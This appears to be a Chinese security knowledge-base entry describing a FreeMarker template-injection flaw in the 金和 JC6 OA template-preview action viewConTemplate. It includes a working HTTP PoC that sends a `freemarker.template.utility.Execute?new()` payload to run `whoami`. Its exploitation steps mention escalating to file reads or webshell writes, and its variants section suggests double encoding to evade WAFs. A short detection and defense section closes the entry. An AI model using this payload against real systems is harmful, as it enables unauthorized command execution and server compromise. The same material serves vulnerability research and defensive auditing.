---
id: web-generic-ssti-jhsoft-portal-template-preview-freemarker-ftl-rce
title: 金和 JC6 OA 模板预览接口 viewConTemplate 把 code 参数写入临时 .ftl 后立即 FreeMarker 渲染：实体反转不拦 FTL，?new Execute 命令执行
type: scenario
domain: web
path: web/generic/ssti
technique: freemarker-temp-ftl-preview-render-ssti
tags:
- java
- freemarker
- ssti
- oa
- template-preview
- file-write
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1154
  verified_at: '2026-12-13T12:12:34+08:00'
  notes: 已对照原文全文与15张截图核对：前端view函数、viewConTemplate落盘ftl、实体反转链、getTemplateTemp渲染回显Execute命令执行均与截图一致；临时目录清理接口clearView与登录态要求按原文未展开，需目标确认
url: /docs/web/generic/ssti/web-generic-ssti-jhsoft-portal-template-preview-freemarker-ftl-rce/
draft: false
kb_aliases:
- viewConTemplate 模板注入
- portalwb-con-template SSTI
- getTemplateTemp 渲染用户输入
- 模板预览写 ftl 渲染注入
- 金和 JC6 模板注入
- 金和 OA 模板预览命令执行
---

## 一句话结论

金和 JC6 OA 的 portal 模板预览功能 `portalwb-con-template!viewConTemplate.action` 把请求参数 `code` 直接写入缓存目录下的 `<uuid>.ftl` 临时文件并用 FreeMarker 立即渲染；对 `code` 只做了 URL 解码和 HTML 实体反转（`&lt;`→`<`、`&quot;`→`"` 等），不限制 FTL 语法，提交 `${"freemarker.template.utility.Execute"?new()("whoami")}` 即可命令执行。

## 原理

- **前端入口**：JSP 中的预览函数生成 `viewConTemplate.action?moduId=${moduId}&code=<encodeURIComponent(编辑器内容)>&uuid=${createUUID()}`，三个参数全由客户端控制。
- **后端落盘**：`PortalwbConTemplateAction.viewConTemplate()` 先拼 `sameName = uuid + ".ftl"`，确保 `TEMPLATE_TEMP_DIR` 存在后 `new FileOutputStream(dir + separator + sameName)`；随后取 `code` 参数，`URLDecoder.decode(code,"UTF-8")`，再执行一串 `replaceAll`：`&lt;`→`<`、`&quot;`→`"`、`&#39;`→`'`、`&gt;`→`>`、`&nbsp;`→空格、去 `<br />`/`<p>`/`</p>`、`&amp;`→`&`，最后 `out.write(code.getBytes())` 写入临时文件。
- **为什么这层"过滤"无效**：这些替换是把 HTML 编辑器提交时转义的实体还原为原始字符，方向恰恰是把攻击者需要的 `<`、`"`、`'` 还原出来，对 FreeMarker 的 `${...}`、`?new` 语法没有任何黑名单或转义作用；`uuid` 只决定文件名，`moduId` 仅作业务参数，都不影响模板内容。
- **立即渲染**：写入后代码调用 `Template template = FreemarkerConfiguration.getTemplateTemp().getTemplate(sameName)`，再 `values.put("ctx", super.getCtx()); template.process(values, pw)` 把渲染结果直接写回 HTTP 响应。`FreemarkerConfiguration` 的静态 `TEMPLATE_TEMP` 是一个 `Configuration`，`setDirectoryForTemplateLoading(new File(PortalTemplateUtil.TEMPLATE_TEMP_DIR))`，即模板根就是刚才写入临时文件的目录——攻击者写的文件同时就是"被加载的模板源"。
- **为什么能执行命令**：目标 FreeMarker 未启用 `ALLOWS_NOTHING_RESOLVER` 等沙箱，默认 `TemplateClassResolver` 允许 `?new()` 实例化实现 `TemplateModel` 的类；`freemarker.template.utility.Execute` 实现 `TemplateMethodModel.exec(List)`，内部 `Runtime.getRuntime().exec(aExecute)` 并回读进程 stdout 返回，因此模板表达式的结果就是命令输出。

## 触发条件

- 目标为金和 JC6 OA（`/jc6` 上下文，`jcs-platform-java-1.5.0.jar` 中 `com.jh.jcs.platform.portalwb.baseaction.PortalwbConTemplateAction`）。
- `/jc6/platform/portalwb/portalwb-con-template!viewConTemplate.action` 可访问；原文请求未携带会话 Cookie 即返回 200，接口可能无需登录或仅需任意会话，按目标确认。
- `moduId`、`uuid` 可任意传值（uuid 仅用作临时文件名，需避免路径分隔符）。
- FreeMarker 未禁用 `?new()`（默认 Configuration 即满足）。

## 利用步骤

1. 从前端 JSP 或路由特征定位模板预览接口：`view()` 中 `art.dialog.open("${ctx}/platform/portalwb/portalwb-con-template!viewConTemplate.action?moduId=...&code=...&uuid=...")`。
2. 直接向该 action 提交表单参数，`code` 传入 FreeMarker 表达式；`moduId`、`uuid` 任取。
3. 观察响应体：`template.process` 把渲染结果写回，命令输出直接回显（原文响应为 `win-47egb5os7nh\administrator`）。
4. 可把 payload 换成读文件/写 webshell 的 FTL 表达式进一步利用；临时目录中会残留 `<uuid>.ftl`，必要时用 `clearView` 一类的清理接口删除。

## PoC

```http
POST /jc6/platform/portalwb/portalwb-con-template!viewConTemplate.action HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

moduId=1&code=${"freemarker.template.utility.Execute"?new()("whoami")}&uuid=1
```

响应体中回显命令执行结果（原文为 `win-47egb5os7nh\administrator`）。

## 变体与关联

- 变体一：同类"预览/编辑"功能把内容写入模板目录后由同一或另一接口渲染，本质都是"写模板文件即 SSTI"；关联 [[web-generic-ssti-freemarker-writable-template-loader-path-audit]]（loader 指向业务可写目录的审计思路）、[[web-generic-ssti-mcms-template-edit-freemarker-rce]]、[[web-generic-ssti-fastcms-template-edit-freemarker-rce]]（后台模板编辑写模板后触发）。
- 变体二：若目标启用了 `ALLOWS_NOTHING_RESOLVER`/`SAFER_RESOLVER`，`?new` 被拦时可参考 [[web-generic-ssti-freemarker-safer-resolver-bypass]] 的绕过手法。
- 变体三：`code` 先经 `URLDecoder.decode`，双重编码可用来绕过只检查原始参数中的 `${` 之类的浅层 WAF。
- 边界：payload 中若含 `<`、`>` 等字符会被 HTML 实体反转影响，使用 `${...}` + 双引号字符串即可，无需尖括号。

## 检测与防御

- 检测：审计中搜索 `new FileOutputStream(...TEMPLATE_TEMP_DIR...)` 与同一请求内 `Configuration.getTemplate(...)`/`template.process(...)` 的组合；运行期 `viewConTemplate.action` 的 `code` 参数出现 `${`、`?new(`、`freemarker.template.utility.Execute`、`Runtime` 等特征，且临时模板目录出现 `.ftl` 新文件随即被请求。
- 防御：模板预览不要"先落盘再渲染"，预览应由受限渲染器完成；FreeMarker 设置 `ALLOWS_NOTHING_RESOLVER` 并移除 `Execute` 等危险类；临时目录设为不可执行上下文、写入后校验模板内容或改用非模板的占位符替换方案；接口加认证与访问控制。
